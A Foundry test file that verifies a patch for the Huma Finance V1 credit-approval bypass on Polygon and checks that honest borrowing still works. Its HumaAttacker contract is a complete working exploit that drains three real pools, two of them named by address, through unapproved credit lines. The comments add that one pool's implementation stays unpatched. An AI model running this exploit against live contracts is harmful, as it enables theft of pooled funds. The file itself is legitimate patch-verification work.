// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Huma Finance V1 credit-approval bypass (Polygon, May 2026).
//
// The fix (patch/fix.diff): BaseCreditPool._updateDueInfo() returns the credit record
// unchanged when the line is below Approved (Deleted or Requested). refreshAccount() can
// then no longer bill a line the Evaluation Agent never approved and flip it to
// GoodStanding, so drawdown() rejects it. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain implementation's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// 0x57107d02... is the implementation behind the native-USDC pool and USDC.e pool A.
// USDC.e pool B delegates to a second, code-identical-in-this-path implementation
// (0x2cffaaf7...) that this patch does not replace.
//
// Run offline: _shared/run_poc.sh 2026-05-HumaCreditApprovalBypass_exp --match-path test/HumaCreditApprovalBypass_patch.sol -vv

interface IHumaPool {
    struct CreditRecord {
        uint96 unbilledPrincipal;
        uint64 dueDate;
        int96 correction;
        uint96 totalDue;
        uint96 feesAndInterestDue;
        uint16 missedPeriods;
        uint16 remainingPeriods;
        uint8 state;
    }

    function requestCredit(uint256 creditLimit, uint256 intervalInDays, uint256 numOfPayments) external;
    function refreshAccount(address borrower) external;
    function drawdown(uint256 borrowAmount) external;
    function approveCredit(
        address borrower,
        uint256 creditLimit,
        uint256 intervalInDays,
        uint256 remainingPeriods,
        uint256 aprInBps
    ) external;
    function poolConfig() external view returns (address);
    function creditRecordMapping(address account) external view returns (CreditRecord memory);
}

interface IHumaPoolCfg {
    function maxCreditLine() external view returns (uint256);
    function pool() external view returns (address);
}

interface IHumaCfg {
    function eaServiceAccount() external view returns (address);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

IHumaPool constant POOL_USDC = IHumaPool(0x3EBc1f0644A69c565957EF7cEb5AEafE94Eb6FcE); // impl 0x57107d02
IHumaPool constant POOL_USDCE_A = IHumaPool(0x95533e56f397152B0013A39586bC97309e9A00a7); // impl 0x57107d02
IHumaPool constant POOL_USDCE_B = IHumaPool(0xe8926aDbFADb5DA91CD56A7d5aCC31AA3FDF47E5); // impl 0x2cffaaf7
IERC20Min constant USDC_NATIVE = IERC20Min(0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359);
IERC20Min constant USDC_BRIDGED = IERC20Min(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
address constant IMPL = 0x57107D02C2B70e09AD77240dBDe7aD77fE91EA1C;
address constant HUMA_CONFIG = 0x03D80E259E34354B552fE5d152D7484192535393; // the pools' _humaConfig

// CreditState enum values (contracts/libraries/BaseStructs.sol)
uint8 constant REQUESTED = 1;
uint8 constant APPROVED = 2;
uint8 constant GOOD_STANDING = 3;

/// The attack from test/HumaCreditApprovalBypass_exp.sol (same calls, same order), moved
/// into its own contract so it can run against both versions.
contract HumaAttacker {
    function run(address profitReceiver) external {
        drainPool(POOL_USDC, USDC_NATIVE);
        drainPool(POOL_USDCE_A, USDC_BRIDGED);
        drainPool(POOL_USDCE_B, USDC_BRIDGED);
        USDC_NATIVE.transfer(profitReceiver, USDC_NATIVE.balanceOf(address(this)));
        USDC_BRIDGED.transfer(profitReceiver, USDC_BRIDGED.balanceOf(address(this)));
    }

    function drainPool(IHumaPool pool, IERC20Min token) public {
        pool.requestCredit(IHumaPoolCfg(pool.poolConfig()).maxCreditLine(), 1, 10);
        pool.refreshAccount(address(this));
        pool.drawdown(token.balanceOf(address(pool)));
    }
}

contract HumaCreditApprovalBypassPatchTest is Test {
    address constant ATTACKER = 0x13B44e416e0f66359502E843AF2e1191f1260DaF;
    string constant PATCHED_RUNTIME = "patch/runtime/0x57107d02c2b70e09ad77240dbde7ad77fe91ea1c.hex";
    bytes4 constant NOT_IN_STATE_FOR_DRAWDOWN = bytes4(keccak256("creditLineNotInStateForDrawdown()"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 86_725_403);
        vm.label(address(POOL_USDC), "Huma USDC Pool");
        vm.label(address(POOL_USDCE_A), "Huma USDC.e Pool A");
        vm.label(address(POOL_USDCE_B), "Huma USDC.e Pool B");
        vm.label(address(USDC_NATIVE), "USDC");
        vm.label(address(USDC_BRIDGED), "USDC.e");
        vm.label(IMPL, "BaseCreditPool impl");
    }

    function _applyPatch() internal {
        vm.etch(IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (HumaAttacker) {
        return new HumaAttacker{salt: keccak256("huma-patch-attacker")}();
    }

    /// Control: on the original code the attack drains all three pools.
    function test_vulnerable_unapprovedLineDrainsPools() public {
        uint256 poolUsdc = USDC_NATIVE.balanceOf(address(POOL_USDC));
        uint256 usdcBefore = USDC_NATIVE.balanceOf(ATTACKER);
        uint256 usdceBefore = USDC_BRIDGED.balanceOf(ATTACKER);
        _newAttacker().run(ATTACKER);
        uint256 usdcProfit = USDC_NATIVE.balanceOf(ATTACKER) - usdcBefore;
        uint256 usdceProfit = USDC_BRIDGED.balanceOf(ATTACKER) - usdceBefore;
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", usdcProfit, 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC.e profit", usdceProfit, 6);
        assertEq(usdcProfit, poolUsdc, "native-USDC pool drained");
        assertGt(usdceProfit, 18_000e6, "USDC.e pools drained");
        assertEq(USDC_NATIVE.balanceOf(address(POOL_USDC)), 0, "pool left empty");
    }

    /// Patched: the same attack reverts at the first drawdown; no pool loses anything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolUsdc = USDC_NATIVE.balanceOf(address(POOL_USDC));
        uint256 poolA = USDC_BRIDGED.balanceOf(address(POOL_USDCE_A));
        uint256 poolB = USDC_BRIDGED.balanceOf(address(POOL_USDCE_B));
        uint256 usdcBefore = USDC_NATIVE.balanceOf(ATTACKER);
        uint256 usdceBefore = USDC_BRIDGED.balanceOf(ATTACKER);

        HumaAttacker attacker = _newAttacker();
        vm.expectRevert(NOT_IN_STATE_FOR_DRAWDOWN);
        attacker.run(ATTACKER);

        emit log_named_decimal_uint("patched: native-USDC pool balance", USDC_NATIVE.balanceOf(address(POOL_USDC)), 6);
        assertEq(USDC_NATIVE.balanceOf(address(POOL_USDC)), poolUsdc, "native-USDC pool keeps its USDC");
        assertEq(USDC_BRIDGED.balanceOf(address(POOL_USDCE_A)), poolA, "pool A keeps its USDC.e");
        // Pool B (unpatched impl) is untouched only because the whole transaction reverts first.
        assertEq(USDC_BRIDGED.balanceOf(address(POOL_USDCE_B)), poolB, "pool B keeps its USDC.e");
        assertEq(USDC_NATIVE.balanceOf(ATTACKER), usdcBefore, "no USDC profit");
        assertEq(USDC_BRIDGED.balanceOf(ATTACKER), usdceBefore, "no USDC.e profit");
    }

    /// Patched, step by step on each pool that runs the patched implementation:
    /// refreshAccount() leaves the line Requested and drawdown() is refused.
    function test_patched_refreshLeavesRequestedLineUndrawable() public {
        _applyPatch();
        HumaAttacker attacker = _newAttacker();
        IHumaPool[2] memory pools = [POOL_USDC, POOL_USDCE_A];
        IERC20Min[2] memory tokens = [USDC_NATIVE, USDC_BRIDGED];
        for (uint256 i; i < 2; ++i) {
            IHumaPool pool = pools[i];
            uint256 poolBal = tokens[i].balanceOf(address(pool));
            vm.startPrank(address(attacker));
            pool.requestCredit(IHumaPoolCfg(pool.poolConfig()).maxCreditLine(), 1, 10);
            pool.refreshAccount(address(attacker));
            IHumaPool.CreditRecord memory cr = pool.creditRecordMapping(address(attacker));
            assertEq(cr.state, REQUESTED, "line stays Requested");
            assertEq(cr.dueDate, 0, "no bill was started");
            assertEq(cr.remainingPeriods, 10, "periods untouched");
            vm.expectRevert(NOT_IN_STATE_FOR_DRAWDOWN);
            pool.drawdown(poolBal);
            vm.stopPrank();
            assertEq(tokens[i].balanceOf(address(pool)), poolBal, "pool keeps its liquidity");
        }
    }

    /// Patched: the honest flow still works. The EA approves a line, the borrower draws,
    /// and refreshAccount() keeps billing an active line.
    function test_patched_approvedLineDrawsAndRefreshes() public {
        _applyPatch();
        address borrower = makeAddr("borrower");
        // The offline snapshot holds only the storage the original exploit touched, so
        // HumaConfig.eaServiceAccount (slot 3) is not in it: install a test EA account.
        address ea = makeAddr("evaluationAgent");
        vm.store(HUMA_CONFIG, bytes32(uint256(3)), bytes32(uint256(uint160(ea))));
        assertEq(IHumaCfg(HUMA_CONFIG).eaServiceAccount(), ea, "EA service account slot");
        // Same for BasePoolConfig.pool (slot 2) and .humaConfig (slot 3), read when the first
        // drawdown distributes income: restore their on-chain values.
        address cfg = POOL_USDC.poolConfig();
        vm.store(cfg, bytes32(uint256(2)), bytes32(uint256(uint160(address(POOL_USDC)))));
        vm.store(cfg, bytes32(uint256(3)), bytes32(uint256(uint160(HUMA_CONFIG))));
        assertEq(IHumaPoolCfg(cfg).pool(), address(POOL_USDC), "pool config slot");

        vm.prank(borrower);
        POOL_USDC.requestCredit(5_000e6, 30, 12);
        vm.prank(ea);
        POOL_USDC.approveCredit(borrower, 5_000e6, 30, 12, 1300);
        assertEq(POOL_USDC.creditRecordMapping(borrower).state, APPROVED, "EA approval still works");

        uint256 poolBefore = USDC_NATIVE.balanceOf(address(POOL_USDC));
        vm.prank(borrower);
        POOL_USDC.drawdown(1_000e6);
        uint256 received = USDC_NATIVE.balanceOf(borrower);
        emit log_named_decimal_uint("patched: honest borrower received", received, 6);
        assertGt(received, 0, "borrower is paid");
        assertLe(received, 1_000e6, "at most the amount borrowed");
        assertEq(poolBefore - USDC_NATIVE.balanceOf(address(POOL_USDC)), received, "paid from the pool");

        IHumaPool.CreditRecord memory cr = POOL_USDC.creditRecordMapping(borrower);
        assertEq(cr.state, GOOD_STANDING, "first drawdown moves the line to GoodStanding");
        assertEq(cr.remainingPeriods, 11, "first bill generated");
        uint64 due = cr.dueDate;

        // An active line is still brought current by the permissionless refresh.
        vm.warp(uint256(due) + 1);
        POOL_USDC.refreshAccount(borrower);
        cr = POOL_USDC.creditRecordMapping(borrower);
        assertEq(cr.dueDate, due + 30 days, "refreshAccount still bills an active line");
        assertEq(cr.remainingPeriods, 10, "one more period billed");
    }
}
